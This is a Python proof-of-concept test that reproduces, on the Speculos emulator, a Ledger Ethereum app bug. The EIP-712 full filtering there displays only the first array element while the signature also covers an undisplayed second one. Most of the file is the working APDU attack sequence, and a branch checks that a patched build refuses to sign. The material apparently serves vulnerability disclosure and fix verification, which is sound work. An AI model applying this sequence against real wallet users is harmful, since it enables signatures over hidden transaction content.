"""
PoC (Speculos/Ragger): EIP-712 "Full Filtering" signs array elements that were
never displayed — Ledger app-ethereum @ 5a489407c3f6a143bed40aa517edd185a4c1850c
(app v1.22.5), reproduced end-to-end on the Speculos emulator (flex target).

Build: the pinned app sources compiled with CAL_TEST_KEY=1, which swaps only
*which* Ledger key the app trusts for filtering metadata (Ledger's published
test key instead of the production key). Every filter signature below is
genuinely verified on-device against that key (legacy PKI path, no certificate
loaded — ledger_pki.c falls back to the compiled-in test public key). Nothing
in the verification logic is bypassed.

Attack flow (identical to the report's APDU table):
  message `Msg2 { string title; uint256[] votes }`, votes = [1, 2]
    * a genuine, verified filter is sent for `title` and for `votes.[]`
      (once, before votes[0]),
    * votes[0] = 1 is displayed on the review screen ("Vote: 1"),
    * votes[1] = 2 is streamed WITHOUT a fresh filter.

Vulnerable build (default, POC_EXPECT=ok):
    * the repeated-occurrence guard (ui_logic.c:172, uninitialized path_crc)
      never fires, so handle_eip712_sign succeeds,
    * the review shows only "Vote: 1" (snapshots saved by --golden_run),
    * the returned signature verifies against the EIP-712 digest of the
      message containing BOTH elements, and does NOT verify against the
      digest of the message containing only the shown element.

Patched build (POC_EXPECT=refused; fix.patch = uint32_t path_crc = 0):
    * SIGN is refused immediately with SWO_REFERENCED_DATA_NOT_FOUND (0x6a88),
      before any review.

Run (from a directory holding ledger_app.toml + build/flex/bin/app.elf, see
speculos/run.sh):
    pytest --device flex --golden_run -s poc_hidden_array_element.py
    POC_EXPECT=refused pytest --device flex -s poc_hidden_array_element.py
"""

import hashlib
import json
import os

import pytest
from ecdsa import SigningKey
from ecdsa.util import sigencode_der
from eth_account import Account
from eth_account.messages import encode_typed_data
from ragger.error import ExceptionRAPDU

CLA = 0xE0
INS_GET_PUBLIC_ADDR = 0x02
INS_EIP712_SIGN = 0x0C
INS_STRUCT_DEF = 0x1A
INS_STRUCT_IMPL = 0x1C
INS_FILTERING = 0x1E

P1_COMPLETE = 0x00
P2_STRUCT_NAME = 0x00
P2_STRUCT_FIELD = 0xFF
P2_ARRAY = 0x0F
P2_SIGN_NEW_IMPLEM = 0x01
P2_FILT_ACTIVATE = 0x00
P2_FILT_MESSAGE_INFO = 0x0F
P2_FILT_RAW_FIELD = 0xFF

SWO_SUCCESS = 0x9000
SWO_REFERENCED_DATA_NOT_FOUND = 0x6A88

BIP32_PATH = "m/44'/60'/0'/0/0"

# ---------------------------------------------------------------------------
# The message: what is signed (votes = [1, 2]) vs. what is shown (votes = [1])
# ---------------------------------------------------------------------------
TYPES = {
    "EIP712Domain": [
        {"name": "name", "type": "string"},
        {"name": "version", "type": "string"},
        {"name": "chainId", "type": "uint256"},
        {"name": "verifyingContract", "type": "address"},
    ],
    "Msg2": [
        {"name": "title", "type": "string"},
        {"name": "votes", "type": "uint256[]"},
    ],
}
DOMAIN = {
    "name": "test",
    "version": "1",
    "chainId": 1,
    "verifyingContract": "0x0000000000000000000000000000000000000000",
}
DATA_SIGNED = {
    "types": TYPES,
    "primaryType": "Msg2",
    "domain": DOMAIN,
    "message": {"title": "t", "votes": [1, 2]},
}
DATA_SHOWN = {
    "types": TYPES,
    "primaryType": "Msg2",
    "domain": DOMAIN,
    "message": {"title": "t", "votes": [1]},
}

# EIP712FieldType (tests/ragger/client/eip712/struct.py)
CUSTOM, INT, UINT, ADDRESS, BOOL, STRING, FIX_BYTES, DYN_BYTES = range(8)

CAL_PEM = os.path.join(os.path.dirname(__file__), "cal.pem")
EXPECT = os.environ.get("POC_EXPECT", "ok")


def apdu(ins: int, p1: int, p2: int, data: bytes = b"") -> bytes:
    assert len(data) <= 0xFF
    return bytes([CLA, ins, p1, p2, len(data)]) + data


def bip32_payload(path: str) -> bytes:
    elements = path.split("/")[1:]
    payload = bytes([len(elements)])
    for element in elements:
        hardened = element.endswith("'")
        value = int(element.rstrip("'")) | (0x80000000 if hardened else 0)
        payload += value.to_bytes(4, "big")
    return payload


def struct_def_field(typedesc: int, key: str, extra: bytes = b"") -> bytes:
    data = bytes([typedesc]) + extra + bytes([len(key)]) + key.encode()
    return apdu(INS_STRUCT_DEF, P1_COMPLETE, P2_STRUCT_FIELD, data)


def struct_field_value(value: bytes) -> bytes:
    # 16-bit BE length prefix (single chunk: all values here are < 0xff)
    return apdu(INS_STRUCT_IMPL, P1_COMPLETE, P2_STRUCT_FIELD,
                len(value).to_bytes(2, "big") + value)


def uint256(value: int) -> bytes:
    return value.to_bytes(32, "big")


# ---------------------------------------------------------------------------
# Filter signatures (genuine, verified on-device against the CAL test key).
# Preimage layout per tests/ragger/client/eip712/InputData.py:
#   magic || chainid(8B BE) || caddr(20B) || schema_hash(28B sha224) || ...
# ---------------------------------------------------------------------------
def filter_signing_context() -> bytes:
    types = json.loads(json.dumps(TYPES))
    for type_name in types:
        types[type_name] = [dict(sorted(field.items())) for field in types[type_name]]
    schema_str = json.dumps(types).replace(" ", "")
    schema_hash = hashlib.sha224(schema_str.encode()).digest()
    chainid = DOMAIN["chainId"].to_bytes(8, "big")
    caddr = bytes.fromhex(DOMAIN["verifyingContract"][2:])
    return chainid + caddr + schema_hash


def sign_filter(payload: bytes) -> bytes:
    with open(CAL_PEM, encoding="utf-8") as pem_file:
        key = SigningKey.from_pem(pem_file.read(), hashlib.sha256)
    return key.sign_deterministic(payload, sigencode=sigencode_der)


def filtering_message_info(display_name: str, filters_count: int) -> bytes:
    payload = bytes([183]) + SIG_CTX + bytes([filters_count]) + display_name.encode()
    sig = sign_filter(payload)
    data = (bytes([len(display_name)]) + display_name.encode() +
            bytes([filters_count, len(sig)]) + sig)
    return apdu(INS_FILTERING, P1_COMPLETE, P2_FILT_MESSAGE_INFO, data)


def filtering_raw_field(path: str, label: str) -> bytes:
    payload = bytes([72]) + SIG_CTX + path.encode() + label.encode()
    sig = sign_filter(payload)
    data = bytes([len(label)]) + label.encode() + bytes([len(sig)]) + sig
    return apdu(INS_FILTERING, P1_COMPLETE, P2_FILT_RAW_FIELD, data)


SIG_CTX = filter_signing_context()


def exchange(backend, payload: bytes):
    # Same pattern as the app's own ragger client: async exchange, no UI action
    rapdu = None
    with backend.exchange_async_raw(payload):
        pass
    rapdu = backend.last_async_response
    assert rapdu is not None
    assert rapdu.status == SWO_SUCCESS, f"APDU refused: {rapdu.status:#06x}"
    return rapdu


def stream_attack(backend):
    """Drive the exact APDU sequence of the report (section 3)."""
    # 1. struct definitions (EIP712Domain, then Msg2)
    exchange(backend, apdu(INS_STRUCT_DEF, P1_COMPLETE, P2_STRUCT_NAME, b"EIP712Domain"))
    exchange(backend, struct_def_field(STRING, "name"))
    exchange(backend, struct_def_field(STRING, "version"))
    exchange(backend, struct_def_field(UINT | (1 << 6), "chainId", bytes([32])))
    exchange(backend, struct_def_field(ADDRESS, "verifyingContract"))
    exchange(backend, apdu(INS_STRUCT_DEF, P1_COMPLETE, P2_STRUCT_NAME, b"Msg2"))
    exchange(backend, struct_def_field(STRING, "title"))
    exchange(backend, struct_def_field(UINT | (1 << 6) | (1 << 7), "votes",
                                       bytes([32, 1, 0])))  # 1 dynamic array level

    # 2. activate full filtering
    exchange(backend, apdu(INS_FILTERING, P1_COMPLETE, P2_FILT_ACTIVATE))

    # 3. domain values
    exchange(backend, apdu(INS_STRUCT_IMPL, P1_COMPLETE, P2_STRUCT_NAME, b"EIP712Domain"))
    exchange(backend, struct_field_value(DOMAIN["name"].encode()))
    exchange(backend, struct_field_value(DOMAIN["version"].encode()))
    exchange(backend, struct_field_value(uint256(DOMAIN["chainId"])))
    exchange(backend, struct_field_value(bytes.fromhex(DOMAIN["verifyingContract"][2:])))

    # 4. declare 2 filters (Title + Vote) — only accepted once the domain is
    #    complete (filtering.c:202-214)
    exchange(backend, filtering_message_info("Dapp", 2))

    # 5. message: title (filtered, shown)
    exchange(backend, apdu(INS_STRUCT_IMPL, P1_COMPLETE, P2_STRUCT_NAME, b"Msg2"))
    exchange(backend, filtering_raw_field("title", "Title"))
    exchange(backend, struct_field_value(b"t"))

    # 6. votes array, 2 elements; filter only before the FIRST element
    exchange(backend, apdu(INS_STRUCT_IMPL, P1_COMPLETE, P2_ARRAY, bytes([2])))
    exchange(backend, filtering_raw_field("votes.[]", "Vote"))
    exchange(backend, struct_field_value(uint256(1)))  # votes[0]: shown
    exchange(backend, struct_field_value(uint256(2)))  # votes[1]: NO FILTER


def device_address(backend) -> str:
    rapdu = exchange(backend, apdu(INS_GET_PUBLIC_ADDR, 0x00, 0x00,
                                   bip32_payload(BIP32_PATH)))
    data = rapdu.data
    pk_len = data[0]
    addr_len = data[1 + pk_len]
    return "0x" + data[2 + pk_len:2 + pk_len + addr_len].decode()


def test_hidden_array_element(backend, scenario_navigator):
    signer = device_address(backend)
    stream_attack(backend)

    sign_apdu = apdu(INS_EIP712_SIGN, P1_COMPLETE, P2_SIGN_NEW_IMPLEM,
                     bip32_payload(BIP32_PATH))

    if EXPECT == "refused":
        # Patched build: the guard fires, signing is refused before any review
        with pytest.raises(ExceptionRAPDU) as exc_info:
            backend.exchange_raw(sign_apdu)
        assert exc_info.value.status == SWO_REFERENCED_DATA_NOT_FOUND, \
            f"expected 0x6a88, got {exc_info.value.status:#06x}"
        print("\nPATCHED BUILD: SIGN refused with SWO_REFERENCED_DATA_NOT_FOUND "
              "(0x6a88) — the guard fired, no review, no signature.")
        return

    # Vulnerable build: the sign command is accepted, a review starts...
    with backend.exchange_async_raw(sign_apdu):
        # ...showing only "Vote: 1" (snapshots saved by --golden_run)
        scenario_navigator.review_approve(test_name="poc_hidden_array_element")
    rapdu = backend.last_async_response
    assert rapdu is not None and rapdu.status == SWO_SUCCESS, \
        f"unexpected sign status: {rapdu and rapdu.status:#06x}"

    v, r, s = rapdu.data[0], int.from_bytes(rapdu.data[1:33], "big"), \
        int.from_bytes(rapdu.data[33:65], "big")

    recovered_signed = Account.recover_message(
        encode_typed_data(full_message=DATA_SIGNED), vrs=(v, r, s))
    recovered_shown = Account.recover_message(
        encode_typed_data(full_message=DATA_SHOWN), vrs=(v, r, s))

    print(f"\ndevice signer                       : {signer}")
    print(f"recovered (message with [1, 2])     : {recovered_signed}")
    print(f"recovered (message with only [1])   : {recovered_shown}")

    # The signature commits to BOTH elements, including the hidden one...
    assert recovered_signed.lower() == signer.lower(), \
        "signature does not match the device signer for the full message"
    # ...and NOT to the message the review actually described
    assert recovered_shown.lower() != signer.lower(), \
        "signature unexpectedly matches the shown-only message"

    print("\nVULNERABILITY REPRODUCED ON SPECULOS: the review showed only "
          "\"Vote: 1\", but the signature commits to votes = [1, 2].")
